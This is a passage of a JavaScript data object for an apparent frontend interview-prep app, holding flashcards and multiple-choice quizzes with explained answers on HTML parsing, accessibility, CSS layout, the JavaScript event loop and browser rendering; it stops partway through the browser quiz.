{
const M=[{"id":"html","n":1,"title":"HTML","meta":"Parsing, a11y, images, forms","lead":"How the browser turns bytes into a DOM, why scripts block that work, and the semantics, image and form features that senior interviews dig into.","secs":[{"id":"html-head","h":"Document structure and the head","k":"1.1","viz2":["ogpreview"],"cards":[["What does &lt;!DOCTYPE html&gt; do?","Puts the browser in standards mode. Without it you get quirks mode with legacy layout rules."],["Why must Open Graph tags be server-rendered?","Link preview bots fetch the HTML without running JavaScript."],["What does rel=\"canonical\" solve?","Duplicate content across several URLs: it tells search engines which URL is the official one."],["Why avoid user-scalable=no?","It blocks pinch zoom, an accessibility failure (WCAG 1.4.4)."]],"iq":[0,0,0,0,0,0]},{"id":"html-parse","k":"1.2","h":"From bytes to DOM","viz":"parseanim","viz2":["domlive"],"cards":[["Name the stages of HTML parsing.","Bytes → characters → tokens → nodes → DOM tree."],["What does a div start tag do to an open p?","It implicitly closes the p."],["What is the preload scanner?","A look-ahead parser that starts fetching URLs it finds in the HTML while the main parser is blocked."],["Why use DevTools Elements instead of View Source?","Elements shows the repaired, live DOM; View Source shows the raw bytes."]],"iq":[0,0,0,0,0,0]},{"id":"html-scripts","k":"1.3","h":"Scripts and the parser","viz":"scriptsanim","cards":[["async vs defer, in one line each","async: run as soon as downloaded, any order. defer: run after parsing, in order."],["What does DOMContentLoaded wait for?","DOM fully parsed and deferred/module scripts executed. Not images."],["Does defer work on inline scripts?","No, it’s ignored for inline classic scripts."],["How do you load a chat widget cheaply?","Load it on interaction or idle (lazyOnload), not in the head."]],"iq":[0,0,0,0,0,0,0]},{"id":"html-a11y","k":"1.4","h":"Semantics and the accessibility tree","viz":"a11ytree","viz2":["landmarks"],"cards":[["Three properties every accessibility node has","Role, name and state (plus relationships)."],["First rule of ARIA","Don’t use ARIA if a native element provides the semantics."],["Accessible name priority (top two)","aria-labelledby, then aria-label."],["When do header and footer become landmarks?","Only when not nested inside article, aside, main, nav or section."]],"iq":[0,0,0,0,0,0,0]},{"id":"html-a11yp","h":"Accessibility in practice","viz":"focusorder","k":"1.5","cards":[["Why use :focus-visible over :focus for outlines?","It shows rings for keyboard users without showing them on mouse clicks."],["What should happen to focus when a dialog closes?","It returns to the element that opened it."],["role=\"status\" is equivalent to…","aria-live=\"polite\" (plus atomic). It announces updates without interrupting."],["What is a roving tabindex?","One tab stop per widget group; arrow keys move focus inside it."]],"iq":[0,0,0,0,0,0],"play":1},{"id":"html-attrs","h":"Global attributes worth knowing","k":"1.6","cards":[["hidden vs inert","hidden: not rendered. inert: rendered but not focusable or clickable and hidden from assistive tech."],["What type are dataset values?","Always strings."],["What problem does translate=\"no\" solve?","Auto-translate rewriting brand names or code, which can also crash React."],["What is DOM clobbering?","Injected elements with ids or names overriding globals like window.config."]],"iq":[0,0,0,0,0],"play":1},{"id":"html-img","k":"1.7","h":"Responsive images","viz":"srcset","cards":[["Why does sizes exist?","Images are chosen before CSS layout is known, so you tell the browser the slot width."],["picture element: two uses","Art direction (different crops) and format fallback (AVIF, WebP, JPEG)."],["How do you prevent image CLS?","Set width and height attributes, or CSS aspect-ratio."],["Should the LCP image be lazy?","No. Eager, with fetchpriority=\"high\"."]],"iq":[0,0,0,0,0,0]},{"id":"html-media","h":"Media, embeds and graphics","k":"1.8","viz":"svgcanvas","cards":[["Requirements for autoplay video","muted, plus playsinline on iOS; handle the play() promise."],["SVG vs canvas in one line each","SVG: DOM shapes, styleable and accessible. Canvas: fast pixels, you handle interaction."],["What is an embed facade?","A lightweight placeholder that loads the real iframe on click."],["What does sandbox on an iframe do by default?","Blocks scripts, forms, popups, top navigation and same-origin access."]],"iq":[0,0,0,0,0,0]},{"id":"html-forms","k":"1.9","h":"Forms the platform already handles","cards":[["How do you set a custom validation message?","input.setCustomValidity(\"message\"); clear it with \"\"."],["Are disabled inputs included in FormData?","No. Use readonly to keep the value."],["autocomplete token for SMS OTP","one-time-code"],[":invalid vs :user-invalid","user-invalid only applies after interaction, so pristine forms aren’t shown red."]],"iq":[0,0,0,0,0,0],"play":1},{"id":"html-native","h":"Native interactive elements","k":"1.10","cards":[["What is the top layer?","A rendering layer above all stacking contexts, used by modal dialogs and popovers."],["popover attribute key behaviours","Top layer, light dismiss, popovertarget toggling, no JS needed."],["Exclusive accordion with details","Give all details the same name attribute."],["Event fired when Esc closes a modal dialog","cancel (then close)."]],"iq":[0,0,0,0,0,0],"play":1},{"id":"html-wc","h":"Web Components","k":"1.11","cards":[["Three Web Component standards","Custom Elements, Shadow DOM, HTML templates and slots."],["How do you theme a shadow component from outside?","CSS custom properties and ::part()."],["Why must custom element names include a hyphen?","To avoid clashing with current or future native elements."],["Which flag lets a custom event escape the shadow root?","composed: true (and usually bubbles: true)."]],"iq":[0,0,0,0,0],"play":1},{"id":"html-seo","h":"Links, SEO and rel attributes","k":"1.12","viz":"crawler","cards":[["Two waves of Google indexing","First the HTML is indexed; later, JS-rendered content after the render queue."],["robots.txt vs meta noindex","robots.txt blocks crawling; noindex prevents indexing (and needs the page to be crawlable)."],["Format Google prefers for structured data","JSON-LD with schema.org types."],["Why rel=\"noopener\" on target=_blank?","It stops the new page controlling window.opener (reverse tabnabbing)."]],"iq":[0,0,0,0,0,0]}],"quiz":[{"q":"The server renders <p><div>Hi</div></p>. What DOM does the browser build?","o":["Exactly what was written","An empty p, then a div, then another empty p","The parser throws","A div wrapping a p"],"a":1,"e":"A div start tag implicitly closes an open p, and the stray </p> creates a new empty p. This causes hydration mismatches."},{"q":"Three dependent scripts in head must run in order without blocking parsing. Which attribute?","o":["async","defer","none","loading=\"lazy\""],"a":1,"e":"defer downloads in parallel and runs scripts in document order after parsing. async runs them in whatever order they finish downloading."},{"q":"What does adding role=\"button\" to a div give you automatically?","o":["Keyboard focus and Enter/Space handling","Only the button role in the accessibility tree","Form submission","Everything a native button has"],"a":1,"e":"ARIA only changes semantics. You still have to add tabindex, key handlers and disabled handling yourself."},{"q":"Viewport 1440px, DPR 2, sizes=\"(max-width:768px) 100vw, 50vw\", candidates 800w, 1200w, 1600w. Which is ideal?","o":["800w","1200w","1600w","It needs CSS to decide"],"a":2,"e":"The slot is 50vw = 720px. 720 × 2 = 1440 pixels needed, and the smallest candidate at or above that is 1600w."},{"q":"A \"Show password\" <button> inside a form has no type attribute. What does clicking it do?","o":["Nothing","Submits the form","Resets the form","Toggles the field"],"a":1,"e":"A button inside a form defaults to type=\"submit\"."},{"q":"Why can lazy-loading your hero image hurt LCP?","o":["Lazy images are lower quality","The browser waits for layout to know whether the image is in view, which delays the fetch","Lazy images skip the cache","It disables srcset"],"a":1,"e":"loading=\"lazy\" defers the fetch until layout confirms the image is near the viewport. The LCP image should be eager, ideally with fetchpriority=\"high\"."},{"q":"What happens if you omit <!DOCTYPE html>?","o":["Nothing changes","The page renders in quirks mode with legacy layout rules","The page fails to load","JavaScript is disabled"],"a":1,"e":"Without a doctype, browsers use quirks mode, which emulates old IE behaviour including a different box model."},{"q":"What does tabindex=\"-1\" do?","o":["Removes the element from the page","Makes it focusable from script but skips it when tabbing","Puts it first in the tab order","Disables it"],"a":1,"e":"Use it for dialog containers, headings you move focus to on route change, and skip-link targets."},{"q":"Minimum contrast for normal body text at WCAG AA?","o":["3:1","4.5:1","7:1","2:1"],"a":1,"e":"4.5:1 for normal text; 3:1 for large text and for UI component boundaries."},{"q":"Why might a muted-less autoplay video not start?","o":["The codec is unsupported","Browser autoplay policies block audible autoplay","The poster attribute is missing","preload is none"],"a":1,"e":"Browsers only autoplay muted media without a user gesture. Handle the promise returned by play()."},{"q":"dialog.showModal() gives you which of these for free?","o":["Only styling","Top layer, focus trapping, Esc to close and an inert background","Animations","Server rendering"],"a":1,"e":"That's why native dialog beats most hand-rolled modals for accessibility."},{"q":"How do you theme the inside of a Shadow DOM component from outside?","o":["Global class selectors","CSS custom properties and ::part()","!important","It is impossible"],"a":1,"e":"Custom properties inherit through the shadow boundary, and ::part exposes chosen internal elements."}]},{"id":"css","n":2,"title":"CSS","meta":"Cascade, box model, layout","lead":"How the cascade decides which declaration wins, how boxes are sized and stacked, and how Flexbox and Grid actually distribute space.","secs":[{"id":"css-cascade","k":"2.1","h":"The cascade and specificity","viz":"specificity","cards":[["Cascade order","Origin & importance, layers, specificity, order."],["Zero-specificity wrapper",":where()"],["Unlayered vs layered styles","Unlayered normal styles win."],["Specificity tuple","(IDs, classes/attrs/pseudo-classes, types/pseudo-elements)"]],"iq":[0,0,0,0,0,0]},{"id":"css-selectors","h":"Selectors and pseudo-classes","viz":"nthchild","k":"2.2","cards":[["Parent selector",":has()"],["Keyboard-only focus ring",":focus-visible"],["Selector matching direction","Right to left"],["Pseudo-element syntax","Double colon: ::before"]],"iq":[0,0,0,0,0,0]},{"id":"css-values","h":"Values, inheritance and units","k":"2.3","cards":[["rem is relative to…","The root font-size"],["em for font-size is relative to…","The parent’s font-size"],["unset means…","inherit if inherited, else initial"],["Fluid font size","clamp(1rem, 2.5vw, 1.5rem)"]],"iq":[0,0,0,0,0,0]},{"id":"css-box","k":"2.4","h":"Box model and formatting contexts","viz":"boxmodel","cards":[["border-box width includes","Content, padding and border."],["Margins collapse in…","Vertical direction, normal block flow."],["Create a BFC","display: flow-root"],["Spacing between flex items","gap"]],"iq":[0,0,0,0,0,0]},{"id":"css-display","h":"Display, visibility and overflow","k":"2.5","cards":[["opacity: 0 receives events?","Yes"],["Removes from accessibility tree","display: none (and visibility: hidden)"],["display: contents","Box disappears; children promoted."],["Screen-reader-only text","Visually-hidden utility class."]],"iq":[0,0,0,0,0,0]},{"id":"css-stack","k":"2.6","h":"Positioning and stacking contexts","viz":"stacking","cards":[["z-index scope","Within one stacking context."],["Fixed breaks inside…","A transformed ancestor."],["Sticky requirement","A threshold such as top: 0."],["Top layer elements","<code>&lt;dialog&gt;</code> modal, popover, fullscreen."]],"iq":[0,0,0,0,0,0]},{"id":"css-layout","k":"2.7","h":"Flexbox and Grid","viz":"flexgrid","cards":[["flex: 1 expands to","1 1 0%"],["Flex overflow fix","min-width: 0"],["Responsive grid one-liner","repeat(auto-fill, minmax(240px, 1fr))"],["Two-dimensional layout","Grid"]],"iq":[0,0,0,0,0,0,0]},{"id":"css-recipes","h":"Layout recipes","k":"2.8","cards":[["Center anything","display: grid; place-items: center"],["Sticky footer rows","auto 1fr auto"],["Push to end in flex","margin-*: auto"],["Align across cards","subgrid"]],"iq":[0,0,0,0,0,0]},{"id":"css-type","h":"Fonts and typography","k":"2.9","cards":[["FOIT vs FOUT","Invisible text vs unstyled (fallback) text."],["CLS-safe fonts","size-adjust + metric overrides"],["Best web font format","WOFF2"],["Readable line length","45–75 characters (max-width: 65ch)"]],"iq":[0,0,0,0,0,0]},{"id":"css-anim","h":"Transitions and animations","viz":"easing","k":"2.10","cards":[["Compositor-friendly properties","transform, opacity (and filter in many cases)"],["Animate between DOM states","View Transitions API"],["Reduced motion query","@media (prefers-reduced-motion: reduce)"],["JS animation API","Web Animations API (element.animate)"]],"iq":[0,0,0,0,0,0]},{"id":"css-modern","k":"2.11","h":"Responsive and modern CSS","cards":[["Declare a container","container-type: inline-size"],["Container-relative unit","cqi"],["Native overlay attribute","popover"],["Colour mixing","color-mix(in oklch, a 40%, b)"]],"iq":[0,0,0,0,0,0]},{"id":"css-responsive","h":"Responsive design and theming","k":"2.12","cards":[["Mobile-first queries use","min-width"],["Theme-aware colour function","light-dark()"],["Fluid font size","clamp()"],["Detect hover capability","@media (hover: hover)"]],"iq":[0,0,0,0,0,0]},{"id":"css-arch","h":"CSS architecture at scale","k":"2.13","cards":[["Zero-runtime CSS-in-JS examples","vanilla-extract, Panda, StyleX"],["Primitive vs semantic tokens","blue-500 vs color-text-primary"],["Order style sources","@layer"],["CSS linting tool","Stylelint"]],"iq":[0,0,0,0,0,0]}],"quiz":[{"q":"Which selector has higher specificity: #nav a or .menu .item a.link?","o":["#nav a, because one ID beats any number of classes",".menu .item a.link, because it has more parts","They tie, so order decides","It depends on @layer"],"a":0,"e":"#nav a is (1,0,1) and .menu .item a.link is (0,3,1). The ID column is compared first."},{"q":"An unlayered rule and a rule in @layer utilities both set color. Which wins (no !important)?","o":["The layered rule","The unlayered rule","Whichever is more specific","The one written last"],"a":1,"e":"Unlayered styles beat every layer. Layer order is checked before specificity."},{"q":"A modal has z-index: 9999 but appears under a header with z-index: 10. Most likely cause?","o":["z-index tops out at 999","An ancestor of the modal creates a stacking context ranked below the header","The modal needs position: static","The header uses !important"],"a":1,"e":"A child can’t escape its parent’s stacking context. Portal the modal to body or use the top layer."},{"q":"A long URL inside a flex item overflows the container. What’s the fix?","o":["flex: 1","min-width: 0 on the flex item","overflow: visible","display: inline-flex"],"a":1,"e":"Flex items default to min-width: auto, which refuses to shrink below the content width."},{"q":"Which of these does NOT create a new stacking context?","o":["opacity: 0.99","transform: translateZ(0)","position: relative with z-index: auto","isolation: isolate"],"a":2,"e":"position: relative only creates a stacking context when z-index is something other than auto."},{"q":"Container queries are better than media queries when…","o":["you target print","a component’s layout should depend on the space it’s given, not the viewport","you need dark mode","you support IE11"],"a":1,"e":"The same card can sit in a sidebar or a main column; container queries respond to that local width."},{"q":"ul li:nth-child(3n+1) selects which items?","o":["3, 6, 9","1, 4, 7, 10","Every third starting at 3","Only the first"],"a":1,"e":"n = 0, 1, 2… gives 1, 4, 7, 10."},{"q":"Why prefer unitless line-height: 1.5 over 1.5em?","o":["It's faster","Children recompute it from their own font size instead of inheriting a fixed pixel value","em is deprecated","No difference"],"a":1,"e":"1.5em is computed once on the parent and inherited as pixels, so larger child text gets cramped lines."},{"q":"Which hides an element visually but keeps it readable by screen readers?","o":["display: none","visibility: hidden","The .sr-only clip pattern","hidden attribute"],"a":2,"e":"display:none, visibility:hidden and hidden all remove the element from the accessibility tree."},{"q":"font-display value that never causes a layout shift from font swapping?","o":["swap","block","optional","fallback"],"a":2,"e":"optional only uses the web font if it's available almost immediately, so it never swaps late."},{"q":"Best easing for an element entering the screen?","o":["ease-in","ease-out","linear","steps(4)"],"a":1,"e":"ease-out starts fast and settles gently, which feels responsive."},{"q":"How do you avoid a dark-mode flash with SSR when the theme is in localStorage?","o":["useEffect to set the class","A small blocking inline script in head that sets the class before paint","CSS transitions","Lazy-load the CSS"],"a":1,"e":"useEffect runs after paint, too late. A tiny inline script, or a cookie the server reads, prevents the flash."}]},{"id":"js","n":3,"title":"JavaScript","meta":"Core, async, modules, memory, patterns, output","lead":"Everything JavaScript interviews test: types and coercion, scope and closures, this and prototypes, the event loop, promises and async patterns, modules, memory, design patterns, implementations, and predict-the-output practice.","secs":[{"id":"js-types","h":"Types and coercion","viz":"coercion","k":"3.1","cards":[["List the falsy values","false, 0, -0, 0n, \"\", null, undefined, NaN"],["typeof null","\"object\" (a historic bug)"],["Safe integer limit","Number.MAX_SAFE_INTEGER = 2^53 − 1"],["Number.isNaN vs isNaN","Number.isNaN does not coerce; global isNaN converts to number first"]],"iq":[0,0,0,0,0,0,0,0],"play":1},{"id":"js-scope","k":"3.2","h":"Execution context, scope and closures","viz":"scope","cards":[["Closure in one sentence","A function plus the variables from where it was defined, kept alive after that scope ends."],["What is the TDZ?","The time before a let, const or class declaration runs, when accessing it throws a ReferenceError."],["Why does let fix the setTimeout loop?","Each iteration gets a fresh binding."],["Name three practical uses of closures","Private state, function factories, debounce and throttle, memoisation, hooks."]],"iq":[0,0,0,0,0,0,0,0],"play":1},{"id":"js-funcs","h":"Functions in depth","k":"3.3","cards":[["call vs apply","Both invoke now; call takes arguments individually, apply takes an array."],["Can arrow functions be constructors?","No: no [[Construct]] and no prototype."],["Currying vs partial application","Currying: one argument at a time. Partial: fix some arguments, any number left."],["Pure function","Same input gives the same output, with no side effects."]],"iq":[0,0,0,0,0,0,0],"play":1},{"id":"js-this","k":"3.4","h":"this and prototypes","viz":"proto","cards":[["this binding priority","new, then explicit (call/apply/bind), then implicit (obj.fn()), then default."],["What does new do (4 steps)?","Create object, link prototype, run constructor with this, return the object unless the constructor returns an object."],["Where do class methods live?","On Class.prototype, shared by all instances."],["Standard way to read an object’s prototype","Object.getPrototypeOf(obj)"]],"iq":[0,0,0,0,0,0,0],"play":1},{"id":"js-objects","h":"Objects, arrays and collections","k":"3.5","cards":[["Five mutating array methods","push, pop, splice, sort, reverse (also shift, unshift, fill)"],["ES2023 non-mutating copies","toSorted, toReversed, toSpliced, with"],["Limits of structuredClone","No functions, DOM nodes or class prototypes."],["freeze vs seal","freeze: no changes at all. seal: values can change, no add or delete. Both shallow."]],"iq":[0,0,0,0,0,0,0],"play":1},{"id":"js-classes","h":"Classes and OOP","k":"3.6","cards":[["How do you check for a private field?","#field in obj (a brand check)"],["Rule for super in derived constructors","Call super() before touching this."],["Where do class field arrows live?","On each instance, not the prototype."],["When is inheritance appropriate?","Stable is-a relationships, such as custom errors or custom elements."]],"iq":[0,0,0,0,0,0],"play":1},{"id":"js-loop","k":"3.7","h":"The event loop","viz":"eventloop","cards":[["Microtask sources","Promise reactions, await continuations, queueMicrotask, MutationObserver."],["Task (macrotask) sources","setTimeout, setInterval, MessageChannel, I/O, UI events."],["When does rendering happen?","Between tasks, after the microtask queue is empty, when a frame is due."],["Long task threshold","50ms"]],"iq":[0,0,0,0,0,0,0,0],"play":1},{"id":"js-async","k":"3.8","h":"Promises and async/await","viz":"debounce","cards":[["Promise states","pending, fulfilled, rejected (settled = fulfilled or rejected)"],["Promise.any rejects when?","Only if every promise rejects, with an AggregateError."],["Parallel awaits","await Promise.all(items.map(fn))"],["Debounce vs throttle","Debounce: after a pause. Throttle: at most once per interval."]],"iq":[0,0,0,0,0,0,0,0],"play":1},{"id":"js-iter","h":"Iterators and generators","k":"3.9","cards":[["Iterator result shape","{ value, done }"],["Make an object iterable","Add a [Symbol.iterator]() method returning an iterator."],["for...in vs for...of","for...in: keys (including inherited). for...of: values of an iterable."],["Async iteration syntax","for await (const x of asyncIterable)"]],"iq":[0,0,0,0,0,0],"play":1},{"id":"js-errors","h":"Error handling","k":"3.10","cards":[["Does fetch reject on 404?","No: check res.ok."],["Global handlers to report errors","window error and unhandledrejection events"],["What do error boundaries miss?","Event handlers, async code, SSR, errors in the boundary itself."],["How do you preserve the original error?","new Error(msg, { cause: original })"]],"iq":[0,0,0,0,0,0],"play":1},{"id":"js-meta","h":"Proxy, Symbols and modern syntax","k":"3.11","cards":[["Proxy vs Reflect","Proxy intercepts; Reflect does the default operation."],["Well-known symbol for for...of","Symbol.iterator"],["What does a tag function receive?","The static strings array, then the interpolated values."],["Lakh-grouped currency","Intl.NumberFormat(\"en-IN\", { style: \"currency\", currency: \"INR\" })"]],"iq":[0,0,0,0,0,0],"play":1},{"id":"js-values","k":"3.12","h":"Values, references and copying","cards":[["Pass by value or reference?","Always by value; object values are references."],["Object.is vs ===","Object.is: NaN equals NaN, +0 differs from −0."],["What does includes use?","SameValueZero"],["Structural sharing","Copy only the changed path; reuse the rest."]],"iq":[0,0,0,0,0,0],"play":1},{"id":"js-impl","h":"Classic implementations","k":"3.13","cards":[["Promise.all edge cases","Empty input, non-promise values, results in order, first rejection."],["reduce with no initial value","Starts from the first element; throws on an empty array."],["Memoize risk","Unbounded cache growth."],["Interview process for implementations","Contract, happy path, edge cases, complexity and tests."]],"iq":[0,0,0,0,0,0,0],"play":1},{"k":"","id":"js-asyncpat","h":"Async patterns in production","cards":[["Promise pool idea","N workers loop, claiming the next index synchronously."],["Why jitter?","To avoid synchronised retry storms."],["Latest-request-wins technique","Abort the previous request, or ignore responses with an old request id."],["Can a promise be cancelled?","No: cancel the underlying work with AbortSignal."]],"iq":[0,0,0,0,0,0,0],"play":1},{"k":"","id":"js-modules","h":"Modules: ESM, CommonJS and bundling","cards":[["ESM vs CJS loading","ESM: static and async. CJS: dynamic and sync."],["What does import() return?","A promise of the module namespace object."],["How many times does a module evaluate?","Once; later imports reuse the instance."],["Why avoid barrel files?","They can pull in many modules and defeat tree shaking."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"js-memory","h":"Memory management and garbage collection","viz":"gcanim","cards":[["GC roots","Globals, the call stack, active closures, the DOM, pending callbacks."],["Generational hypothesis","Most objects die young."],["Top React leak source","Effects without cleanup (listeners, intervals, subscriptions)."],["WeakMap key requirement","Keys must be objects, held weakly."]],"iq":[0,0,0,0,0,0]},{"k":"","id":"js-patterns","h":"Design patterns in JavaScript","cards":[["Observer vs pub-sub","Observer: subject knows its observers. Pub-sub: a broker decouples publishers and subscribers."],["Strategy pattern","Interchangeable algorithms behind one interface, often an object map."],["Facade example","An api.ts hiding fetch, headers, retries and errors."],["Natural singleton in JS","An ES module exporting an instance."]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"js-output","h":"Predict the output: interview snippets","cards":[["[1,2,3].map(parseInt)","[1, NaN, NaN]"],["typeof typeof 1","\"string\""],["Object keys from objects","Become \"[object Object]\", so they collide; use Map."],["[] == ![]","true"]],"iq":[0,0,0,0,0,0,0]}],"quiz":[{"q":"What does this log? console.log(1); setTimeout(()=>console.log(2)); Promise.resolve().then(()=>console.log(3)); console.log(4);","o":["1 2 3 4","1 4 3 2","1 4 2 3","1 3 4 2"],"a":1,"e":"Synchronous code runs first (1, 4), then the microtask queue drains (3), then the timer task runs (2)."},{"q":"Accessing a let variable before its declaration line…","o":["returns undefined","throws a ReferenceError because of the temporal dead zone","returns null","works if it is in the same block"],"a":1,"e":"let and const are hoisted but stay uninitialized until their declaration runs."},{"q":"const f = obj.greet; f(); inside an ES module. What is this inside greet (a regular function)?","o":["obj","window","undefined","f"],"a":2,"e":"A plain call in strict mode, which modules always use, leaves this as undefined."},{"q":"You need results from 3 independent APIs and want to show partial data even if one fails. Which combinator?","o":["Promise.all","Promise.allSettled","Promise.race","Promise.any"],"a":1,"e":"allSettled never rejects and gives you a status and value or reason for each promise."},{"q":"Search-as-you-type should call the API once the user pauses typing. Use…","o":["throttle","debounce","requestAnimationFrame","setInterval"],"a":1,"e":"Debounce waits for a quiet period. Throttle would still fire on a fixed rhythm while the user types."},{"q":"Why does a recursive Promise.resolve().then(loop) freeze the page while a recursive setTimeout(loop) does not?","o":["Promises are slower","The microtask queue must fully drain before rendering, so rendering never gets a turn","setTimeout runs on another thread","It does not freeze"],"a":1,"e":"Rendering only happens between tasks, after the microtask queue is empty."},{"q":"What is typeof null?","o":["\"null\"","\"object\"","\"undefined\"","\"none\""],"a":1,"e":"A legacy bug kept for compatibility. Check null with === null."},{"q":"[10, 9, 1].sort() returns…","o":["[1, 9, 10]","[1, 10, 9]","[10, 9, 1]","[9, 10, 1]"],"a":1,"e":"The default sort compares string forms: \"1\" < \"10\" < \"9\". Pass (a, b) => a - b."},{"q":"const n = 0; n || 10 and n ?? 10 give…","o":["10 and 10","10 and 0","0 and 10","0 and 0"],"a":1,"e":"|| falls back on any falsy value; ?? only on null or undefined."},{"q":"fetch(\"/api\") returns 500. What happens?","o":["The promise rejects","The promise resolves; res.ok is false","An exception is thrown synchronously","The browser retries"],"a":1,"e":"fetch only rejects on network errors. Check res.ok and throw yourself."},{"q":"Which can't be used with new?","o":["Function declaration","Class","Arrow function","Function expression"],"a":2,"e":"Arrow functions have no [[Construct]], prototype or own this."},{"q":"What does Object.freeze(obj) do to obj.nested.value?","o":["Freezes it too","Nothing, freeze is shallow","Deletes it","Throws"],"a":1,"e":"Nested objects stay mutable. Deep-freeze recursively if needed."},{"q":"Which statement about ES module imports is true?","o":["They are copies of values","They are live, read-only bindings","They can be reassigned","They load synchronously in browsers"],"a":1,"e":"Importers see the exporter’s updates but can’t assign to them."},{"q":"A component adds a window resize listener in useEffect with no cleanup. Result after mounting it 50 times?","o":["One listener","50 listeners: a leak and repeated work","Browser removes them","React removes them"],"a":1,"e":"Each mount adds a listener; without cleanup they accumulate and keep closures alive."},{"q":"Best way to limit 1,000 uploads to 5 at a time?","o":["Promise.all on all","A promise pool with 5 workers","setTimeout between each","Promise.race"],"a":1,"e":"A pool runs at most N tasks concurrently."},{"q":"const a = {}; a[{}] = 1; a[{x:1}] = 2; Object.keys(a).length is…","o":["2","1","0","Error"],"a":1,"e":"Both keys stringify to \"[object Object]\"."},{"q":"Which pattern replaces a growing switch over payment providers?","o":["Singleton","Strategy","Facade","Command"],"a":1,"e":"A map of interchangeable strategies behind one interface."},{"q":"Promise.resolve().then(()=>console.log(\"a\")); setTimeout(()=>console.log(\"b\")); console.log(\"c\"); prints…","o":["a b c","c a b","c b a","a c b"],"a":1,"e":"Sync first, then the microtask, then the task."}]},{"id":"browser","n":4,"title":"Browser internals","meta":"Navigation, rendering, events","lead":"What happens from typing a URL to pixels on screen, which CSS changes are cheap or expensive, how events travel, and how Core Web Vitals measure all of it.","secs":[{"id":"br-nav","k":"4.1","h":"From URL to first paint","viz":"navigate","cards":[["Connection setup steps","DNS, TCP (or QUIC), TLS"],["Critical rendering path","DOM, CSSOM, render tree, layout, paint"],["Early resource discovery","Preload scanner"],["Warm up a critical origin","<code>&lt;link rel=\"preconnect\"&gt;</code>"]],"iq":[0,0,0,0,0,0]},{"id":"br-net","h":"HTTP and the network layer","k":"4.2","cards":[["HTTP/2 key feature","Multiplexed streams on one connection"],["HTTP/3 transport","QUIC (UDP)"],["Idempotent methods","GET, HEAD, PUT, DELETE, OPTIONS"],["Rate-limit status","429 + Retry-After"]],"iq":[0,0,0,0,0,0]},{"id":"br-render","k":"4.3","h":"The rendering pipeline","viz":"pipeline","cards":[["Pipeline stages","Style, layout, paint, composite"],["Layout thrashing fix","Batch reads, then writes"],["Skip off-screen rendering","content-visibility: auto"],["Cheapest updates","transform, opacity"]],"iq":[0,0,0,0,0,0]},{"id":"br-perf","h":"Runtime performance and the frame budget","viz":"frame","k":"4.4","cards":[["Long task threshold","50ms"],["Frame budget at 60Hz","~16.7ms"],["Yield to the main thread","scheduler.yield() / setTimeout chunking"],["Off-main-thread compute","Web Workers"]],"iq":[0,0,0,0,0,0]},{"id":"br-events","k":"4.5","h":"Events: capture, target, bubble","viz":"propagation","cards":[["Event phases","Capture, target, bubble"],["target vs currentTarget","Where it happened vs whose listener runs"],["Bubbling focus events","focusin, focusout"],["Remove many listeners at once","AbortController signal"]],"iq":[0,0,0,0,0,0]},{"id":"br-dom","h":"DOM APIs and observers","viz":"io","k":"4.6","cards":[["Visibility detection","IntersectionObserver"],["Element size changes","ResizeObserver"],["DOM changes","MutationObserver"],["Batch inserts","DocumentFragment / replaceChildren"]],"iq":[0,0,0,0,0,0]},{"id":"br-apis","h":"Browser APIs you will use","k":"4.7","cards":[["Cancel fetch","AbortController / AbortSignal.timeout"],["Deep clone","structuredClone"],["Cross-tab messaging","BroadcastChannel"],["Unique ids","crypto.randomUUID()"]],"iq":[0,0,0,0,0,0]},{"id":"br-vitals","k":"4.8","h":"Core Web Vitals","cards":[["LCP good","≤ 2.5s"],["INP good","≤ 200ms"],["CLS good","≤ 0.1"],["Field data source","CrUX / RUM (web-vitals library)"]],"iq":[0,0,0,0,0,0]},{"id":"br-bundle","h":"Bundling and loading performance","k":"4.9","cards":[["Tree shaking requires","Static ES modules, no side effects"],["Lazy-load in React","React.lazy + Suspense / dynamic import()"],["Bundle analysis","rollup-plugin-visualizer / webpack-bundle-analyzer"],["Long-term caching","Content-hashed filenames"]],"iq":[0,0,0,0,0,0]},{"id":"br-devtools","h":"Debugging with DevTools","k":"4.10","cards":[["Find leaks with","Heap snapshot comparison + retainers"],["Slow interaction tool","Performance panel + throttling"],["Unused code tool","Coverage tab"],["Log without editing code","Logpoints"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"br-workers","h":"Web Workers and off-main-thread work","cards":[["Workers can’t access","The DOM"],["Zero-copy messaging","Transferable objects"],["Worker RPC library","Comlink"],["SharedArrayBuffer requires","COOP + COEP (cross-origin isolation)"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"br-realtime","h":"Real-time data: WebSockets, SSE and polling","cards":[["SSE direction","Server to client only"],["Reconnect strategy","Exponential backoff, a maximum, and jitter"],["Find dead sockets","Heartbeat ping and pong"],["Catch up after a disconnect","Request messages after the last known id"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"br-i18n","h":"Internationalisation: languages, dates, plurals and RTL","cards":[["Format Indian numbers","<code>new Intl.NumberFormat('en-IN')</code>"],["RTL-safe margin-left","<code>margin-inline-start</code>"],["Pseudo-localisation finds…","Hard-coded text and layouts that break with longer words"],["Language of the page for screen readers","<code>lang</code> on the html element"]],"iq":[0,0,0,0,0,0],"play":1}],"quiz":[{"q":"Which CSS property is cheapest to animate?","o":["left","width","transform","margin-top"],"a":2,"e":"transform runs on the compositor and skips both layout and paint."},{"q":"Reading el.offsetHeight right after setting el.style.width forces…","o":["a repaint only","a synchronous layout (reflow)","nothing until the next frame","a network request"],"a":1,"e":"The browser has to bring layout up to date to give you a correct value. In a loop, that’s layout thrashing."},{"q":"In event delegation on a <ul>, which property tells you which <li> was clicked?","o":["event.currentTarget","event.target (often with .closest)","this","event.srcList"],"a":1,"e":"currentTarget is the ul the listener is on. target is the actual element clicked."},{"q":"Which metric replaced FID as a Core Web Vital?","o":["TBT","INP","TTI","FCP"],"a":1,"e":"INP replaced FID in March 2024. It covers every interaction, not just the first."},{"q":"Why does HTTP/2 make domain sharding an anti-pattern?","o":["HTTP/2 forbids multiple domains","It multiplexes many requests over one connection, so extra domains just add DNS and TLS cost","Sharding breaks HTTPS","Browsers block it"],"a":1,"e":"Sharding worked around HTTP/1.1’s limit of about six connections per host. Multiplexing removed that limit."},{"q":"Your page never uses the back/forward cache. A likely reason is…","o":["It uses React","An unload event listener","It uses HTTP/2","It has images"],"a":1,"e":"unload handlers, Cache-Control: no-store on the document, and open connections such as WebSockets disqualify a page."},{"q":"At 60 fps, what is the frame budget?","o":["33 ms","16.7 ms","8.3 